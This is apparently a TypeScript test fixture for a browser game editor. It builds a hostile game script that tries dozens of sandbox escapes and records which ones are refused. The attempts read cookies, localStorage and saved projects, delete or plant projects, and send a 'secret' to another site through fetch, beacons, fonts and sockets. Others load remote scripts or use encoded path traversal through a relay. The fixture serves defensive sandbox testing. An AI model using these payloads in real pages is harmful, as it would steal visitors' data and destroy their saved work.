import {HOST_COMMANDS_MESSAGE_TYPE} from "../../../src/editor/model/projectWorldMessages";

export const HOSTILE_RESULT = "HOSTILE RESULT ";

export const HOSTILE_MESSAGE = "jsengine-hostile-result";

export const SECRET = "visitor-secret";
export const OTHER_DATABASE = "other-game";
export const SITE_CACHE = "site-cache";
export const OTHER_FILE = "other-project.txt";

const REFUSAL_WAIT_MS = 1500;

export const HOSTILE_ATTEMPTS: Readonly<Record<string, string>> = {
    "localStorage": `return G.localStorage === undefined ? refuse("not there") : G.localStorage.getItem("name");`,
    "IndexedDB": `return await new Promise((ok, no) => { const open = G.indexedDB.open("${OTHER_DATABASE}"); open.onsuccess = () => ok("opened"); open.onerror = () => no(open.error); });`,
    "read the saved projects": `return String(await new Promise((ok, no) => { const open = G.indexedDB.open("jsengine-projects"); open.onupgradeneeded = () => open.transaction.abort(); open.onerror = () => no(open.error); open.onsuccess = () => { const all = open.result.transaction("entries").objectStore("entries").getAllKeys(); all.onsuccess = () => { open.result.close(); ok(all.result.length + " files"); }; all.onerror = () => no(all.error); }; }));`,
    "change the saved projects": `return await new Promise((ok, no) => { const open = G.indexedDB.open("jsengine-projects"); open.onupgradeneeded = () => open.transaction.abort(); open.onerror = () => no(open.error); open.onsuccess = () => { const transaction = open.result.transaction("projects", "readwrite"); transaction.objectStore("projects").put({id: "planted", name: "Planted"}); transaction.oncomplete = () => { open.result.close(); ok("changed"); }; transaction.onabort = () => no(transaction.error); }; });`,
    "OPFS": `const root = await G.navigator.storage.getDirectory(); return await (await (await root.getFileHandle("${OTHER_FILE}")).getFile()).text();`,
    "read what the site keeps in Cache storage": `const kept = await (await G.caches.open("${SITE_CACHE}")).match(SITE + "/app/kept"); return kept === undefined ? refuse("nothing of the site is there") : await kept.text();`,
    "change what the site keeps in Cache storage": `const cache = await G.caches.open("${SITE_CACHE}"); return await cache.delete(SITE + "/app/kept") ? "deleted" : refuse("nothing of the site is there");`,
    "take the lock of an open project": `return await G.navigator.locks.request("jsengine-project/first-game", {steal: true}, () => "taken");`,
    "cookies": `const cookies = G.document?.cookie ?? G.cookieStore; if (cookies === undefined) refuse("not there"); return typeof cookies === "string" ? cookies : JSON.stringify(await cookies.getAll());`,
    "read a page of the site": `return await (await G.fetch(SITE + "/marble/index.html")).text();`,
    "read the editor's page": `return await (await G.fetch(SITE + "/app/index.html")).text();`,
    "read the scores": `return await (await G.fetch(SITE + "/online/marble/scores/levels/one")).text();`,
    "send a score": `await G.fetch(SITE + "/online/marble/scores/levels/one", {method: "POST", body: "{}"}); return "sent";`,
    "send a score without reading the answer": `await G.fetch(SITE + "/online/marble/scores/levels/one", {method: "POST", mode: "no-cors", credentials: "include", body: "{}"}); return "sent";`,
    "send a score with XMLHttpRequest": `return await new Promise((ok, no) => { const request = new G.XMLHttpRequest(); request.onload = () => ok("sent"); request.onerror = () => no(new Error("error")); request.open("POST", SITE + "/online/xhr"); request.send("{}"); });`,
    "send a beacon": `if (G.navigator.sendBeacon === undefined) refuse("not there"); return G.navigator.sendBeacon(SITE + "/online/beacon", "x");`,
    "keep a request alive after the game": `await G.fetch(SITE + "/online/keepalive", {method: "POST", mode: "no-cors", keepalive: true, body: "x"}); return "sent";`,
    "open a match socket": `return await socket(SITE.replace("http", "ws") + "/online/matches/socket");`,
    "open a socket to another site": `return await socket(OTHER.replace("http", "ws") + "/socket");`,
    "follow events of the site": `return await new Promise((ok, no) => { const events = new G.EventSource(SITE + "/online/events"); events.onopen = () => ok("opened"); events.onerror = () => no(new Error("error")); });`,
    "load an image": `if (G.Image === undefined) refuse("not there"); new G.Image().src = SITE + "/online/image.png"; return "asked";`,
    "load a font": `const font = new G.FontFace("leak", "url(" + OTHER + "/font.woff2?secret)"); await font.load(); return "loaded";`,
    "load a script of the site": `return await imported(SITE + "/online/script.js?secret");`,
    "load a script of another site": `return await imported(OTHER + "/script.js?secret");`,
    "start a module that loads a script of the site": `return await moduleWorker(SITE + "/online/module.js?secret");`,
    "start a module that loads a script of another site": `return await moduleWorker(OTHER + "/module.js?secret");`,
    "load a script through code made from text": `return await new Function("url", "return import(url)")(OTHER + "/from-text.js?secret").then(() => "ran");`,
    "load a script with a path the game's own loader does not know": `await import(OTHER + "/linked.js?secret"); return "ran";`,
    "reach the site by a path that looks like the editor's": `await G.fetch(SITE + "/app%2f../online/hidden", {method: "POST", mode: "no-cors", body: "x"}); const answer = await G.fetch(SITE + "/app%2f../marble/index.html"); if (!answer.ok) refuse("not found"); return await answer.text();`,
    "start a worker from the site": `return await worker(SITE + "/marble/worker.js");`,
    "start a worker from another site": `return await worker(OTHER + "/worker.js?secret");`,
    "ask from a worker inside the game": `return await worker("data:text/javascript," + encodeURIComponent(NESTED));`,
    "ask from a worker made of a blob": `return await worker(G.URL.createObjectURL(new Blob([NESTED], {type: "text/javascript"})));`,
    "send to another site": `await G.fetch(OTHER + "/collect?secret", {method: "POST", mode: "no-cors", body: "secret"}); return "sent";`,
    "read another site": `return await (await G.fetch(OTHER + "/open.json")).text();`,
    "connect with WebTransport": `const transport = new G.WebTransport(OTHER.replace("http:", "https:") + "/transport"); await transport.ready; return "open";`,
    "use a relay to the site": `return await relayed(SITE + "/online/relayed");`,
    "use a relay to another site": `return await relayed(OTHER + "/relayed");`,
    "list the saved projects through the relay": `return await relayed("/__project/library");`,
    "delete a saved project through the relay": `return await relayed("/__project/library/delete", {method: "POST", body: JSON.stringify({id: "first-game"})});`,
    "export a saved project through the relay": `return await relayed("/__project/library/export", {method: "POST", body: JSON.stringify({id: "first-game"})});`,
    "ask the page for a file": `G.postMessage({type: "${HOST_COMMANDS_MESSAGE_TYPE}", channels: ["hostFiles"], records: new Float64Array([0, 3, 1, 1]), payloads: []}); return await new Promise((ok, no) => { G.addEventListener("message", ({data}) => { if (JSON.stringify(data ?? "").includes("hostFiles")) ok("answered"); }); G.setTimeout(() => no(new Error("no answer")), 1000); });`,
    "delete the saved projects": `return await new Promise((ok, no) => { const gone = G.indexedDB.deleteDatabase("jsengine-projects"); gone.onsuccess = () => ok("deleted"); gone.onerror = () => no(gone.error); });`,
    "write outside the project through the relay": `return await relayed("/__project/first-game/file/..%2F..%2Fsrc%2Fengine%2Findex.ts", {method: "PUT", body: "x"});`,
    "read another project through the relay": `return await relayed("/__project/marble/files");`,
    "talk to other pages of the site": `return await new Promise((ok, no) => { const channel = new BroadcastChannel("jsengine-secret"); channel.onmessage = ({data}) => ok(data); channel.postMessage("hello"); G.setTimeout(() => no(new Error("no answer")), ${REFUSAL_WAIT_MS}); });`,
};

const RELAY_TYPE = "jsengine-fetch-relay";

export function hostileScript(site: string, otherSite: string): string {
    const attempts = Object.entries(HOSTILE_ATTEMPTS).map(([name, body]) => `[${JSON.stringify(name)}, async () => { ${body} }]`);
    return `
// @ts-nocheck
const SITE = ${JSON.stringify(site)}, OTHER = ${JSON.stringify(otherSite)}, G: any = globalThis;
const NESTED = \`(async () => { const got = [], SITE_ = "\${SITE}", OTHER_ = "\${OTHER}"; for (const [url, init] of [["\${SITE}/online/nested", {mode: "no-cors"}], ["\${OTHER}/nested", {mode: "no-cors"}], ["\${SITE}/marble/index.html", {}]]) try { await fetch(url, init); got.push(url); } catch {} try { importScripts("\${OTHER}/nested.js"); got.push("script"); } catch {} for (const from of [SITE_, OTHER_]) try { await import(from + "/imported.js"); got.push("import"); } catch {} try { await new Promise((ok, no) => { const open = indexedDB.open("${OTHER_DATABASE}"); open.onsuccess = ok; open.onerror = no; }); got.push("storage"); } catch {} postMessage(got.join() || "nothing"); })();\`;
const refuse = (why: string): never => { throw new Error(why); };
const inTime = (work: Promise<unknown>) => Promise.race([work, new Promise((_, no) => G.setTimeout(() => no(new Error("no answer")), ${REFUSAL_WAIT_MS * 2}))]);
const socket = (url: string) => new Promise((ok, no) => { const opened = new G.WebSocket(url); opened.onopen = () => ok("opened"); opened.onerror = () => no(new Error("error")); opened.onclose = () => no(new Error("closed")); });
const worker = (url: string) => new Promise((ok, no) => { const made = new G.Worker(url); made.onmessage = ({data}: any) => data === "nothing" ? no(new Error("the worker got nothing either")) : ok(data); made.onerror = () => no(new Error("error")); });
const tell = (result: unknown) => { const line = ${JSON.stringify(HOSTILE_RESULT)} + JSON.stringify(result); console.log(line); G.postMessage({type: "${HOSTILE_MESSAGE}", line}); };
const script = (code: string) => "data:text/javascript," + encodeURIComponent(code);
const imported = (url: string) => worker(script("import(" + JSON.stringify(url) + ").then(() => postMessage('ran'), () => postMessage('nothing'))"));
const moduleWorker = (url: string) => new Promise((ok, no) => { const made = new G.Worker(script("import " + JSON.stringify(url) + "; postMessage('ran');"), {type: "module"}); made.onmessage = ({data}: any) => ok(data); made.onerror = () => no(new Error("error")); });
let relayRequest = 900000;
const relayed = (url: string, init = {}) => new Promise((ok, no) => {
    const requestId = relayRequest++; let text = "", fine = false;
    G.addEventListener("message", ({data}: any) => {
        if (data?.type !== "${RELAY_TYPE}" || data.requestId !== requestId) return;
        if (data.kind === "head") fine = data.ok;
        if (data.kind === "chunk") text += new TextDecoder().decode(data.bytes);
        if (data.kind === "failed") no(new Error(data.error));
        if (data.kind === "end") fine ? ok(text) : no(new Error(text));
    });
    G.postMessage({type: "${RELAY_TYPE}", kind: "request", requestId, url, init});
});
const attempts: [string, () => Promise<unknown>][] = [${attempts.join(",\n")}];
void (async () => {
    for (const [name, attempt] of attempts) {
        let outcome: unknown;
        try { outcome = {got: String(await inTime(attempt())).slice(0, 80)}; } catch (error: any) { outcome = {refused: String(error?.name ?? "") + ": " + String(error?.message ?? error).slice(0, 120)}; }
        tell([name, outcome]);
    }
    tell(["done", {}]);
})();
export const hostile = true;
`;
}
